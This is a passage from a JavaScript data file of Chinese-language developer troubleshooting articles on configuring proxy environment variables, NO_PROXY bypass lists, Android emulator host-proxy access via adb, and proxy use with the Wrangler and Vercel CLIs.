          '绝大多数现代桌面端代理软件界面里都贴心地内置了一个「复制环境变量命令」一键菜单（分 CMD / PowerShell / Bash 三项按钮）。要注意两点实战细节：**1. 有些老软件一键复制的命令里偏偏同时硬带着一条 `all_proxy=socks5://127.0.0.1:7890`**——正如 TK-217 讲过的，遇到 Python 工具链极易当场报错缺乏 `PySocks`！手动删去那行 `socks5://` 只保留标准 `http://` 最稳；**2. 任何时候优先采用客户端强有力的 `TUN` 模式直接接管系统网卡，即可把精力从没完没了切来切去配环境彻底解放出来**！',
        ],
      },
    ],
    troubleshooting: {
      symptom: '我在 PowerShell 运行了 `notepad $PROFILE` 修改完保存了函数，重开新窗口却弹出红字报错说“在此系统上禁止运行脚本” (`ExecutionPolicy`)！',
      diagnosis: [
        '这是 Windows 10/11 原厂预设严厉的安全保护策略（默认 PowerShell `Restricted` 限制执行包括你个人 `.ps1` Profile 在内的一切脚本文件！）。',
        '以当前普通用户身份执行一条合法安全官方放行命令：`Set-ExecutionPolicy -ExecutionPolicy RemoteSigned -Scope CurrentUser`（只允许运行你本机自己写出的本地脚本，仍严密阻拦网上下来的未签名恶意远方脚本），回车按 `Y` 确认后重开 PowerShell 立即畅快激活你的个人函数！',
      ],
    },
    riskAndRollback: {
      riskNote: '不要把带有特定代理服务器密码认证（甚至带明文公司内网账户账号口令）的代理 URL 字符串永久塞入共享多用户的 Windows 机器级 (`Machine`) 全局系统环境变量里，不仅污染其他低权限服务进程还会令账号密码在任何无害子进程调试信息里曝光。',
      rollbackSteps: [
        '若曾经向 Windows 永久环境变量写入了过期垃圾 `HTTP_PROXY` / `HTTPS_PROXY`，打开控制面板「编辑账户的环境变量」或者在 PowerShell 运行 `[Environment]::SetEnvironmentVariable("HTTPS_PROXY", $null, "User")` 与 `"HTTP_PROXY"` 将其彻底清除并重启终端。',
        '针对不想在 PowerShell 记长串函数名，也可以给上面的 `Enable-Proxy` / `Disable-Proxy` 起顺手别名如 `Set-Alias pon Enable-Proxy` 和 `poff` 极大提升输入爽度。',
      ],
    },
    faqs: [
      {
        q: '“在 PowerShell 7（微软新版跨平台开源 `pwsh`）里面，那个令人抓狂的 `curl` 假别名问题还存在吗？”',
        a: '令人鼓舞的好消息：**从 PowerShell Core 6 及现代 PowerShell 7 (`pwsh`) 起，微软官方终于彻底听取全球开发者吐槽直接删掉了那个极其坑人的 `curl` / `wget` 冲突别名！** 只要你在现代 Win11 装上了最新款 `pwsh 7`（极其建议通过官方 Store 或 `winget install Microsoft.PowerShell` 替换古老的蓝框 5.1），你在终端敲的 `curl` 就是百分之百原汁原味真正的 `curl.exe`；唯有打开 Windows 原配老蓝框 PowerShell 5.1 时仍需时刻牢记敲全称 `curl.exe` 避坑！',
      },
      {
        q: '“为什么我在 CMD 输入 `set HTTP_PROXY=http://127.0.0.1:7890` 有效，但关掉再打开新 CMD 窗口又没有了？我想让它永久有又不想用全机冲突变量怎么办？”',
        a: '其实在现代日常开发机中，**根本不该让终端代理变量永久写死占座**——正如我们前文提到的，**开启代理软件自带的 `TUN` 虚拟网卡模式** 才是能让全电脑、全终端窗口在打开代理的时候全自动无缝生效、一退出代理软件瞬间 0 秒自动还原直连且完全不会在任何窗口留下半个僵尸变量的终极零维护方案！',
      },
    ],
    references: [
      { label: 'Microsoft Learn: PowerShell About Environment Variables & Profiles', url: 'https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_environment_variables' },
      { label: 'Microsoft Learn: PowerShell Set-ExecutionPolicy Docs', url: 'https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.security/set-executionpolicy' },
    ],
    relatedSlugs: [
      'nodejs-fetch-undici-not-respecting-http-proxy',
      'wsl2-mirrored-networking-mode-proxy-sync',
      'windows-winget-chocolatey-scoop-proxy-setup',
    ],
    relatedBrands: ['huanqiuti', 'shanyue', 'jilian'],
    diagramId: 'TK-SVG-31',
    updatedAt: '2026-12-10',
  },
  {
    id: 'TK-230',
    slug: 'postman-apifox-insomnia-and-curl-local-bypass',
    shelf: 'C6',
    title: 'API 调试工具 Postman / Insomnia 开了系统代理却连不上本地 `localhost:3000` 后端？本地环回豁免规则',
    seoTitle: 'Postman连不上localhost开启系统代理解决：NO_PROXY全能配置与Bypass',
    seoDescription: '解决后端与前端工程师开着本地7890系统代理用Postman、Insomnia、Apifox或curl调试本地http://localhost:3000接口时报错502 Bad Gateway或请求绕路超时问题，详解NO_PROXY全能回环私网排除清单与工具内部Proxy Bypass设置。',
    primaryKeyword: 'Postman连不上localhost开启系统代理解决',
    searchIntent: '研发痛点 / API 调试',
    lead: '前后端联调最经典让人一头雾水的小插曲：自己在本地明明把后端开发服务器稳稳跑在了 `http://localhost:3000`（或者 `127.0.0.1:8080`），浏览器能直接刷出接口 JSON；结果兴冲冲打开 **Postman / Insomnia / Apifox** 发送一条测试 POST 请求，满屏幕却直接弹出一记莫名其妙的 **`Error: connect ECONNREFUSED` 或者代理返回的 `502 Bad Gateway`**！明明调试的都是同一台电脑自己肚子里跑着的 localhost，它吃饱了撑的往海外绕哪门子圈？',
    principleSummary: '多数现代独立桌面 API 调试客户端（基于 Electron/Chromium 构建）为了方便开发顺带测试海外接口，出厂往往默认开启了 **“Use the system proxy（追随系统默认代理）”**。问题出在部分调试工具或者老版网络库在解析了 `Use system proxy` 后，**如果操作系统的代理绕过名单 (`Bypass List`) 与环境变量 `NO_PROXY` 没有覆盖完全（比如某些老配置只写了 `localhost` 却漏了 `127.0.0.1` 和 `::1` 与常见局域网段，甚至某些调试客户端内部设置根本不尊重操作系统的 Bypass 名单！）**，调试软件傻乎乎地把去往 `localhost:3000` 的接口请求当成外部域名直接递交给了本地 `7890` 端口甚至进一步推向远端节点导致当场报错崩溃！',
    sections: [
      {
        heading: '看清为什么浏览器自己好使，API 客户端与测试脚本偏偏掉进坑里',
        paragraphs: [
          '现代 Chrome/Safari 浏览器早就在内核源代码层把 `localhost`、`*.localhost` 与 `127.0.0.1` 写死了高优先级安全本地豁免保护（绝不随便往外扔）；可许多第三方的开发调试小工具或老旧脚本库（比如老版 Postman 特定代理模块、某些测试 Runner 或者带复杂环境变量的 `curl`）却极其死板——你只要在环境变量里设了 `HTTP_PROXY` 却忘了配套写上全套 **`NO_PROXY`**，或者在工具自身界面内手动勾了「Global Proxy Configuration」而未写豁免，它们就真的会把你写给 `127.0.0.1` 的接口请求一板一眼拿去敲 `127.0.0.1:7890` 大门！',
          '更危险的情况发生在当你在局域网内调试同事那台 IP 为 `192.168.10.88:8000` 的内网联调测试服或者 Docker 本地容器接口时：一旦漏写私网豁免直接甩给代理软件，如果你的代理软件当时又刚好错误地发向海外落地（或被远端节点拒绝私网回流），瞬间连不上报错！',
        ],
      },
      {
        heading: '通用开发机黄金 `NO_PROXY` 全能排除字串 + Postman/Insomnia 防呆配置',
        paragraphs: [
          '无论你是在配置桌面操作系统、Docker、`curl` 还是 Postman，把下面这串行业经过百般打磨标准统一的 **`NO_PROXY`** 排除清单牢牢刻在环境配置里（注意有些软件认 **`NO_PROXY` 大写**，极少数古老 Unix 工具却偏偏只认小写 **`no_proxy`**，在 Linux/macOS 脚本里直接大小写齐设更加天衣无缝！），同时进 Postman/Insomnia 的「Settings → Proxy」确认打开或填写 `Proxy Bypass`。',
        ],
        codeBlock: {
          lang: 'bash',
          title: '全平台开发终端标准 NO_PROXY 排除串 & curl --noproxy 强制局部直连指令',
          code: `# 1. 万能通用局部与私网直连排除串（涵盖 IPv4/IPv6 回环、RFC1918三大私网及内部后缀）：
export NO_PROXY="localhost,127.0.0.1,::1,*.local,*.home.arpa,10.0.0.0/8,172.16.0.0/12,192.168.0.0/16"
export no_proxy="$NO_PROXY"

# 2. 在 curl 单次临时调试本地服务时，直接加 --noproxy "*" 彻底跳过所有环境变量与代理强直连：
curl --noproxy "*" http://localhost:3000/api/health

# 3. 若 Postman / Insomnia 已开了系统代理总爱报 502 连不上内网 IP：
#    -> 前往 Postman Settings -> Proxy -> 在 "Proxy Bypass" 框内填入：
#       localhost, 127.0.0.1, ::1, 192.168.0.0/16, 10.0.0.0/8, *.local
#    (或干脆把调试本地接口的 Postman 直接把「Use System Proxy」先关掉！)`,
        },
      },
      {
        heading: '警惕某些工具根本不懂 CIDR 网段写法的暗坑（如不懂 `192.168.0.0/16` 只认 `*` 通配）！',
        paragraphs: [
          '这是一个在老工程开发软件间真实存在的细节差异陷阱：**标准的 Go/Node `undici`/现代 `curl` 都能完美看懂 `192.168.0.0/16` 这种斜杠 CIDR 网段掩码写法；可遗憾的是偏偏有少数基于早期特定 Java / Python 旧库甚至某些桌面界面工具，它压根看不懂 `/16` 斜杠掩码！** 遇到那些古董软件（例如在前篇 TK-222 讲过的 Java Gradle `nonProxyHosts` 甚至部分老版系统组件），它们只认识星号通配或者网段前缀，比如写 **`192.168.*`** 与 **`10.*`**。在实际调试如果配了 `/16` 发现依然不听话，加进 `192.168.*` 兼看客户端内置「绕过列表」往往立刻生效。',
        ],
      },
    ],
    troubleshooting: {
      symptom: '我在 Postman Proxy Settings 里面明明完全关掉了 Use System Proxy 和 Custom Proxy，可向 `http://localhost:3000` 发请求却依然卡住或者报错连接超时！',
      diagnosis: [
        '优先排查 **两件事**：① **你的桌面代理软件本身是不是此时正开着强力的全局 `TUN` 模式**、而且配置里还忘记把回环和本地段放行（甚至你写的目标并不是 `localhost` 而是一个指着 `127.0.0.1` 的本机自定义调试域名如 `dev.mysite.com`，参考 TK-191，被代理核心抢走去外网找 127.0.0.1 了！）；',
        '② **在现代 MacBook / Windows 调试常见“IPv4 vs IPv6 监听撕裂坑”**：很多新版 Node.js / Vite / Next.js 本地开发后端默认仅绑定在 IPv4 `127.0.0.1:3000` 或相反仅仅绑定了 IPv6 `[::1]:3000`——而 Postman 请求 `localhost` 时按系统默认优先尝试另一个协议直接被拒！试着把 URL 里的 `localhost` 分别直接明确手写改换成 **`127.0.0.1:3000`**（兼顾确保系统本地服务正常监听），往往瞬间豁然开朗！',
      ],
    },
    riskAndRollback: {
      riskNote: '如果在代理客户端自己的核心规则集（或 Postman 全局忽略列表）里把一个极其广泛甚至写错拼写的通配词（例如随手写了 `*` 或 `*.com`）加进了 `NO_PROXY` 旁路之中，将直接使全部走环境变量与桌面端口的请求一夜回到解放前全部跳过代理撞死墙内！',
      rollbackSteps: [
        '核查 `NO_PROXY` 中绝对只允许出现极其明确精准的内网与私有地址（回环、`192.168.*`、`10.*`、`172.16.*` 及明确的内部私有域后缀如 `*.home.arpa`、`*.corp.internal`）。',
        '若调试极其急切需要确认某个本地服务究竟自己挂了还是被代理干扰了，最省心测试法则：使用上面那条 **`curl --noproxy "*" http://127.0.0.1:3000/...`**，一秒绕过全机代理变量直接验本地后端接口生死！',
      ],
    },
    faqs: [
      {
        q: '“在 Postman 进行接口调试的时候，有没有办法仅让某几个特定请求或者海外域名集合才走我电脑代理，其他普通测试一概不走代理呀？”',
        a: '可以！最省心极客的协作方法完全不用在 Postman 设置页里不停切开关——直接**打开桌面端代理客户端（如 Clash Verge）的「规则模式 (Rule)」兼配齐系统代理 / TUN 模式，并在 Postman 保持开启「Use System Proxy」加上完整的本地私网 Bypass 名单**！这样你调 `localhost:3000` 或公司内网库全走直连飞快，同一时间切到另一个标签页调海外 Stripe / OpenAI 接口测试直接无缝穿过专线机场出网，两边丝毫不乱跑！',
      },
      {
        q: '“为什么有时候我明明写了 `NO_PROXY=127.0.0.1,localhost`，可我的代理软件里面却看到来自内部某工具的记录跳出去了？”',
        a: '请立刻检查是不是你所访问的服务实际上写成了局域网宿主机另一张网卡的具体 IP（比如 `192.168.10.50`）或是主机名（如 `MY-DESKTOP`）而不包含在 `127.0.0.1` 里面，或者是这个特定工具根本就没读取系统 `NO_PROXY` 环境变量（部分老旧 CLI 与部分 Node/Go 自写第三方包仅硬读 `HTTP_PROXY` 却偷懒漏写对 `NO_PROXY` 解析支持，此时只有开规范配置的客户端 **`TUN` 虚拟网卡** + 内置完善规则才能一刀兜死不出错）！',
      },
    ],
    references: [
      { label: 'Postman Official Platform & Network Proxy Configuration', url: 'https://www.postman.com/' },
      { label: 'curl Official Manual: --noproxy Option Reference', url: 'https://curl.se/docs/manpage.html#--noproxy' },
    ],
    relatedSlugs: [
      'hosts-file-behavior-under-system-proxy-vs-tun',
      'powershell-and-cmd-proxy-env-persistence-trap',
      'clash-tun-breaks-local-smb-and-ssh-to-lan',
    ],
    relatedBrands: ['huanqiuti', 'shanyue', 'jilian'],
    diagramId: 'TK-SVG-31',
    updatedAt: '2026-12-10',
  },
  {
    id: 'TK-231',
    slug: 'android-emulator-and-ios-simulator-proxy-debug',
    shelf: 'C6',
    title: '移动开发调试：Android Emulator (`10.0.2.2`) 与 Xcode iOS Simulator 如何共享宿主机代理抓包？',
    seoTitle: 'Android模拟器10.0.2.2共享电脑代理：与iOS Simulator网络互通抓包调试',
    seoDescription: '解决移动App开发在电脑端使用Android Studio模拟器与macOS Xcode iOS Simulator测试海外接口时无法连网或直连失败的痛点，详解Android模拟机默认专用宿主机映射网关IP 10.0.2.2兼adb一键代理注入、Xcode模拟器直接继承Mac宿主代理机理。',
    primaryKeyword: 'Android模拟器10.0.2.2共享电脑代理',
    searchIntent: '移动研发 / 模拟器',
    lead: '在电脑上面开着 Android Studio 写 App 调试海外登录（例如接入 Google Sign-In 或海外接口），顺手到安卓模拟器里面的 Wi-Fi 高级代理设定填上 `127.0.0.1:7890`——满心以为跟宿主机共用同一台电脑肯定通了，结果打开模拟器的 Chrome 浏览器却立马提示无网络连接、连本地接口都报错！怎么隔壁 macOS 的 **Xcode iOS Simulator** 什么也不用设自己就通网了，偏偏 Android Emulator 像失聪一样？',
    principleSummary: '两个移动开发官方虚拟机的底层网络架构设计截然不同：**Xcode iOS Simulator** 本质是直接寄生在 macOS 宿主机网络内核之上的轻量用户态隔离沙盒环境，共享 Mac 的同一个回环网卡与网关路由（只要你 Mac 开好了系统代理或更佳的 **`TUN` 模式**，iOS 模拟器直接丝滑同步上网零门槛）；而 **Android Studio Emulator** 运行在完整的 QEMU/KVM 硬件虚拟化 Linux 沙盒机里面，具有**自己彻底独立的虚拟网卡与独立的 `127.0.0.1` 回环空间**！在 Android QEMU 虚拟交换机设计规范里，**宿主机电脑被固定映射到那个神奇特殊专属网关 IP 地址——`10.0.2.2`（切记不是 `127.0.0.1`！）**，且必须确保桌面代理客户端打开了 **`allow-lan: true`** 允许来自外部虚拟机桥接网卡的入站请求。',
    sections: [
      {
        heading: '理解 Android Emulator 四张默认保留虚拟 IP 地图（别再填错 `127.0.0.1`！）',
        paragraphs: [
          'Android 官方模拟机内置了一个精巧的小型虚拟路由网关（`10.0.2.0/24`），在模拟器内的 App 代码或网络设置视角中，有三个关键门牌号死死记牢就能省去无数排错冤枉时间：',
          '• **`127.0.0.1`**：指向 **Android 模拟器系统自己肚子里面**（所以填它去找电脑上的 7890 永远扑空报错！）。',
          '• **`10.0.2.2`**：官方专门预留写死的 **宿主机电脑本尊回环别名 (`Host Loopback`)**——你在模拟器里请求 `10.0.2.2:7890` 就等同于直接敲电脑本机的代理监听口；请求 `10.0.2.2:3000` 就直接连通你在电脑上刚起的后端本地测试服务器！',
          '• **`10.0.2.3`**：模拟器内置的虚拟 DNS 中继服务。',
        ],
      },
      {
        heading: '用一条 `adb` 命令一秒向 Android 模拟器动态设置兼撤销宿主机代理',
        paragraphs: [
          '不用每次开模拟机都费劲去用鼠标戳模拟器桌面那个小设置界面点十几下才能填进去 `10.0.2.2`！只要电脑连着 `adb` 工具（甚至不用重启模拟器内部网络！），终端敲进一行 `adb shell settings put global http_proxy` 秒级生效（且用完记得用对应 delete/put `:0` 干净清掉，免得下次关闭桌面代理时模拟器卡死断网！）；当然如果你桌面端开着强力的 **TUN 虚拟网卡**，多数现代版 Android Emulator 底层外网包亦有机会在宿主机路由层直接穿走 TUN 免设端口，唯独需要接抓包或受阻时配齐 `10.0.2.2` 最万无一失！',
        ],
        codeBlock: {
          lang: 'bash',
          title: 'Android Studio 模拟器 adb 一键绑定 10.0.2.2 代理与测试完清理撤销指令',
          code: `# 前提：确保电脑桌面客户端已开启 Allow LAN (允许局域网接入) 兼宿主机防火墙放行端口 7890！

# 1. 一键向正在运行的 Android 模拟器写入宿主机共享混合代理口 10.0.2.2:7890：
adb shell settings put global http_proxy 10.0.2.2:7890

# 2. 若需进一步从终端启动模拟器直接挂载代理参数兼自定义外部干净 DNS（冷启动加参防模拟器内部假 DNS 卡死）：
# emulator -avd Pixel_8_API_35 -http-proxy http://10.0.2.2:7890 -dns-server 223.5.5.5,8.8.8.8

# 3. 调试完之后必须习惯性清空全局代理还原，防止桌面不挂代理时模拟器断网：
adb shell settings put global http_proxy :0`,
        },
      },
      {
        heading: 'Xcode iOS Simulator 在开启代理/TUN 时的唯一暗礁：TLS 证书与 DNS 同步慢',
        paragraphs: [
          '前面说过 iOS Simulator 默认乖乖共享宿主 Mac 的网络。如果你打开电脑端的 **TUN 模式（配合规范 Fake-IP / 分流）**，iOS 模拟器跑起海外服务极其丝滑！唯独有两个开发时常遇小坑需要注意：第一，**若你只是想用电脑上某工具做纯本地 HTTP 抓包调试（如 Charles/Proxyman 安装了开发自签根证书在 Mac 钥匙串）**，请千万记住 **iOS 模拟器拥有独立于宿主 Mac 之外的模拟手机自己内置根证书库！** 必须额外按对应规范把测试证书 `.pem` 拖进模拟器的手机屏幕点击信任安装（且绝不可将未知非自生成第三方证书乱塞！）；第二，切换电脑代理开关或节点后若 iOS 模拟器突然卡 DNS，直接重启一下模拟器或点 Mac 端刷新缓存即可迅速对齐。',
        ],
      },
    ],
    troubleshooting: {
      symptom: '我明明敲好了 `adb shell settings put global http_proxy 10.0.2.2:7890`，电脑客户端也开了 `Allow LAN`，可模拟器浏览器打开还是直连报错或代理里完全没动静！',
      diagnosis: [
        '优先检查 **两大常漏开关与限制**：① 某些新版 Android 模拟器内核或者老安卓镜像中，通过 `settings put global http_proxy` 改完之后必须进模拟器内 **Wi-Fi 设置页面断开重连一次或重启一次虚拟机实例**才被全部后台 App/WebView 重新读取（或者改用上面第二条命令直接在启动模拟器时传入 `-http-proxy http://10.0.2.2:7890` 参数最霸道彻底生效！）；',
        '② **注意你的宿主机 Windows Defender 防火墙 / macOS 防火墙是不是拦截了来自模拟器虚拟端口的入站请求！** 兼检查你的代理桌面端是不是因为绑定只写了 `bind-address: 127.0.0.1` 导致即便打开了某些字段实际并没监听在可接收外部虚拟接口的 `0.0.0.0` / `*` 上（必须确认 `Allow LAN` 真正在监听 `*:<端口>`！）。',
      ],
    },
    riskAndRollback: {
      riskNote: '如果仅仅为了让 Android 模拟器连通而贸然去电脑全局客户端长期一直开启无任何认证限制的 **`allow-lan: true`**（监听在 `0.0.0.0:7890`），当你的开发笔记本哪天背到咖啡店、酒店或公共大厅连上公共 Wi-Fi，同一张无线网络下的任何人扫描都能顺着你开放的 7890 口肆意蹭走你的机场流量兼监听！务必养成“不调模拟器或出了家门就随手把 `allow-lan` 关掉”的习惯或者在客户端设定内网网段限定与密码鉴权！',
      rollbackSteps: [
        '调试一旦结束或发生模拟器彻底死机断网（因为你后来关闭了桌面代理软件但忘了清除模拟器内部永久保存的 `global http_proxy`！），连接模拟器运行 `adb shell settings put global http_proxy :0`（或者进模拟器 Wi-Fi 设置手动将代理切回 None）立即全面复活正常默认连接。',
        '若发现安卓 App 内部分第三方 SDK 压根故意忽略掉系统 `global http_proxy`（出于防中间人抓包保护故意用原生直连！），不要浪费时间改模拟器代理字段——直接在宿主机桌面电脑开启高兼容性的 **`TUN` 虚拟网卡模式**，在更底层的网络层完美兼容拦截接管模拟器发出的全部外向连线！',
      ],
    },
    faqs: [
      {
        q: '“为什么用着最新 Android 模拟器开电脑端 **`TUN 模式`** 的时候，有时不用折腾 `10.0.2.2`，但唯独国内正常网页很快，海外谷歌却提示无网？”',
        a: '极其隐蔽的一个经典底层坑！Android Emulator 启动后内部自带的虚拟网卡向外部查 DNS 时，默认会偷偷去使用启动时刻宿主机物理网卡上当时拿着的 DNS（比如直接拿着家里光猫国内老 DNS 甚至通过虚拟引擎绕过系统去发包！）。解决方法是在启动模拟器加一个 `-dns-server` 兼确保桌面代理客户端配置好正确的 `tun.dns-hijack` 或者最干脆直接在启动命令行带上 **`-http-proxy http://10.0.2.2:7890`** 让浏览和接口稳妥穿过代理端远程解析！',
      },
      {
        q: '“如果用的是插真机 USB 线连接电脑做真机 Android/iPhone 调试，能填 `10.0.2.2` 吗？”',
        a: '绝对不行！`10.0.2.2` 是电脑本地运行的软件仿真器 (`Android Emulator QEMU`) 内部虚构出来的网关门牌号。如果连的是你手里的**真实物理手机**（通过同一局域网 Wi-Fi 与电脑相连，且桌面端开了 `Allow LAN`），手机上必须填写**你那台开发电脑在当前 Wi-Fi 局域网下真实的局域网 IP（比如 `192.168.10.50:7890`）**；如果手机甚至不方便连 Wi-Fi 只能插纯 USB 线调试，则可以通过极其巧妙的 **`adb reverse tcp:7890 tcp:7890`** 把手机内部的本地 7890 口反向映射穿 USB 线直连回电脑的 `127.0.0.1:7890`（此时真机手机就可以填 `127.0.0.1:7890` 兼甚至不用电脑开危险的 `Allow LAN` 对外网暴露端口！安全极了！）。',
      },
    ],
    references: [
      { label: 'Android Developer Docs: Emulator Networking & 10.0.2.2 Address Space', url: 'https://developer.android.com/studio/run/emulator-networking' },
      { label: 'Apple Developer Docs: Xcode Simulator & Networking Overview', url: 'https://developer.apple.com/documentation/xcode/running-your-app-in-simulator-or-on-a-device' },
    ],
    relatedSlugs: [
      'postman-apifox-insomnia-and-curl-local-bypass',
      'mobile-hotspot-sharing-proxy-to-other-devices',
      'jetbrains-ide-and-gradle-maven-jvm-proxy-flags',
    ],
    relatedBrands: ['huanqiuti', 'shanyue', 'jilian'],
    diagramId: 'TK-SVG-33',
    updatedAt: '2026-12-10',
  },
  {
    id: 'TK-232',
    slug: 'cloudflare-workers-wrangler-and-vercel-cli-proxy',
    shelf: 'C6',
    title: '前端部署工具 `wrangler` (Cloudflare) 与 `vercel` CLI 在国内发布卡顿报错的代理环境变量写法',
    seoTitle: 'Cloudflare wrangler CLI走代理部署配置：Undici代理与OAuth回调避坑',
    seoDescription: '解决国内全栈/前端开发人员在终端运行Cloudflare Workers Wrangler CLI (v3/v4)与Vercel CLI执行login、whoami或deploy时频繁遇到FetchError/超时报错的问题，详解Undici环境下HTTPS_PROXY与NODE_USE_ENV_PROXY=1精准配合及本地OAuth回调端口防抢占策略。',
    primaryKeyword: 'Cloudflare wrangler CLI走代理部署配置',
    searchIntent: '部署工具 / Edge CLI',
    lead: '平时部署静态博客、Edge Functions 到 Cloudflare Pages/Workers 或者 Vercel 时，只要打开终端敲下 `npx wrangler pages deploy` 或者 `vercel --prod`——浏览器登录网页明明白白能秒开，偏偏黑框终端里不是卡死在 `Attempting to login via OAuth` 回调失败，就是部署打包刚上传到半路啪地爆出一句 **`Error: Request failed / FetchError`**！根源还是那两个老冤家：Node.js 底层网络栈的代理失明症与登录回环地址劫持。',
    principleSummary: '现代化部署 CLI 工具（特别是 Cloudflare **Wrangler v3/v4** 与 Vercel CLI）全基于 Node.js 开发并在底层广泛使用自带高性能的 `undici` / `fetch` 发起 Cloudflare/Vercel REST API 大文件分片提交！想让它在终端里稳如泰山走完鉴权与几十兆资产上传，需同时搞定两条生命线：**1. 数据链路层**：要么全电脑打开稳妥可靠的 **`TUN` 虚拟网卡**，要么在终端精确设置标准的 **`HTTPS_PROXY=http://127.0.0.1:7890` + `NODE_USE_ENV_PROXY=1`**（兼确认 `NO_PROXY` 包含 `localhost,127.0.0.1`，绝不能用残缺的 `socks5://`）；**2. `OAuth` 浏览器授权回调保卫战**：Wrangler 登录时会在本机随机起一个临时端口 `http://localhost:8976/oauth/callback` 等浏览器跳回来交令牌——一旦 `localhost` 没被代理绕过或者你的网络分流给浏览器与终端分派了跨洲乱跳 IP，鉴权照样当场作废！',
    sections: [
      {
        heading: 'Wrangler & Vercel CLI 零失败环境初始化三步验证命令',
        paragraphs: [
          '在敲任何正式的部署生产发布命令行之前，养成先运行一次极轻量的只读身份检查（`wrangler whoami` 或 `vercel whoami`）确认接口与账号授权状态完全通畅的习惯！特别是使用 Node.js 24 环境时配合 `NODE_USE_ENV_PROXY=1`，连以前某些版本 Wrangler 被迫在源码外硬挂第三方代理库才能穿出境的毛病全部一举扫清；若在 Cloudflare 网页授权阶段遇到浏览器登录成功回跳本地却显示连接失败，第一时间查看 `NO_PROXY` 与代理软件系统绕过列表有没有把 `localhost` 和 `127.0.0.1` 漏掉！',
        ],
        codeBlock: {
          lang: 'bash',
          title: 'Cloudflare Wrangler 与 Vercel CLI 正确注入终端代理环境变量并验真命令',
          code: `# 1. 注入标准全兼容代理环境（确保 Node 24+ 强制遵从环境代理且绝对保护 localhost 回调直连！）
export HTTP_PROXY="http://127.0.0.1:7890"
export HTTPS_PROXY="http://127.0.0.1:7890"
export NO_PROXY="localhost,127.0.0.1,::1,192.168.0.0/16,10.0.0.0/8"
export NODE_USE_ENV_PROXY=1

# 2. 先验证账号令牌与 API 连通性（切勿盲目直接大文件强推发布）：
npx wrangler whoami

# 3. 无头远程服务器/CI 环境推荐免浏览器授权模式：直接使用官网生成的最小权限 API Token：
# export CLOUDFLARE_API_TOKEN="your_scoped_pages_deploy_token"
# npx wrangler pages deploy ./dist --project-name=your-site`,
        },
      },
      {
        heading: '免去本地浏览器 OAuth 回调烦扰的高阶开发姿势：`Scoped API Token`',
        paragraphs: [
          '如果你是在云端开发机、SSH 远程跳板终端或者经常遇到某些插件与浏览器的本地回环回调 (`localhost:8976`) 摩擦冲突，其实根本不需要每次执行 `wrangler login` 费劲去拉起本地浏览器弹窗交互！前往 Cloudflare（或 Vercel）控制台的安全设置，手动创建一个**严格遵循最小权限原则（仅授予指定单一项目 Pages Edit 或 Workers Deploy 权限，切勿图省事用拥有全账号删除权力的 Global API Key！）的专属 API Token**，在发布窗口临时传入 `CLOUDFLARE_API_TOKEN`（或者在 Vercel 传入 `--token`），零浏览器跳转一杆到底直接发版成功！',
        ],
      },
      {
        heading: '上传几百张静态图片大构建包时的节点稳定度要求',
        paragraphs: [
          '像 Astro 生成整站包含几百个 HTML、图片、搜索 JSON 索引的静态构建包（`dist/`）在执行 `wrangler pages deploy` 时，往往会在几秒钟之内瞬间并行发起上百次 `HTTPS PUT/POST` 小资产校验与并发分块上传！如果当时连接的是一台极易触发端口拥堵丢包、或者连接并发上限卡得极死的高延迟劣质公网小机场节点，很容易传到一半 `80%` 突然报超时掉线重传——面对静态站点发布与 CI 推流，请务必切换到高并发稳健的优质 **IEPL/IPLC 专线（香港/日本/新加坡或美西稳健线）**。',
        ],
      },
    ],
    troubleshooting: {
      symptom: '我敲 `npx wrangler login` 后浏览器打开授权页面点完允许，跳转 `http://localhost:8976/oauth/callback?...` 时页面却白屏报错代理 502 或找不到网站！',
      diagnosis: [
        '第一时间排查浏览器那一边（Chrome/Edge）在跳转回 **`localhost:8976`** 的一刹那是不是错误把 `localhost` 塞进了某个代理扩展（比如 ZeroOmega 忘记在绕过列表包含 `localhost` / `<local>`）或者没有在系统代理旁路/代理核心 `NO_PROXY` 中豁免回环！',
        '另外一种极隐蔽情况：**终端里的 Wrangler CLI 启动时正运行在一个开启了系统 `TUN` 的环境，或者浏览器自身卡死占用了端口**——查看跳转地址栏，如果那一串带 `code=` 的完整 `http://localhost:8976/oauth/callback?...` URL 已经明确出现在你浏览器地址栏里只是页面转圈没加载进终端，直接复制浏览器地址栏完整 URL 在当前电脑另一终端窗口执行 `curl --noproxy "*" "<那串完整回调URL>"` 立马就能亲手把授权递进正在等待的 Wrangler 进程手里，一秒神级救场过关！',
      ],
    },
    riskAndRollback: {
      riskNote: '在把包含 `CLOUDFLARE_API_TOKEN` 或 `VERCEL_TOKEN` 的部署环境变量配置到本机项目根目录 `.env` 准备提速操作时，务必极其严格地检查项目 `.gitignore` 是否已经完整屏蔽了 `.env` 文件——否则一旦运行 `git push` 把高权限部署令牌直接推上了公共或半公开仓库，黑客一分钟内即可接管删改你线上的网站生产内容！',
      rollbackSteps: [
        '部署发布指令遇异常中断或怀疑某张部署令牌不小心泄露在日志里，第一时间前往 Cloudflare / Vercel Dashboard 吊销废除该旧 Token 密钥重新生成。',
        '若设置 `HTTPS_PROXY` 等变量后反而影响了本地 `wrangler dev` 启动模拟运行 Worker 时去访问同一本地机器起着的其它本地 API 接口，记得务必清理终端变量或配好完整 `NO_PROXY`（开发预览本地服务期也可优先使用健康 `TUN` 配合私有豁免无需手动频繁 `export` 环境变量）。',
      ],
    },
    faqs: [
      {
        q: '“为什么用 `wrangler dev` 在本地运行调试 Workers，打开里面的边缘端 `fetch()` 去访问外部测试 URL 时老是提示连不上代理？”',
        a: '因为 `wrangler dev`（底层使用 `workerd` 沙盒核心运行本地模拟环境）同样运行在高度受限的独立 C++ 沙盒进程之内，它并不去理会你普通浏览器的系统 HTTP Proxy 设置（甚至 `HTTPS_PROXY` 环境变量有时对 `workerd` 内外网穿透支持存在差异）！因此要在本地开着 `wrangler dev` 畅通调用境外 API 进行真实联调时，**开启代理软件的完整系统级 `TUN` 模式** 是最最省心全盘接管 `workerd` 进程发包出站的标准王道解法！',
      },
      {
        q: '“在电脑连着代理执行发布上传 Cloudflare Pages 时，选香港节点还是选美国节点上传更快、更不容易报错？”',
        a: '因为 Cloudflare 全球拥有极其密集强大的香港与亚太边缘接入点（`Anycast` 就近入网进 Cloudflare 骨干网直达部署接口），只要选的是稳定健康的**香港或者新加坡专线节点**（低丢包不限并发、延迟极低 `30–60ms`），实际大文件并发校验与上传吞吐体验往往比绕跨整个太平洋去美西还要干脆利落好几倍，丝毫不必舍近求远！',
      },
    ],
    references: [
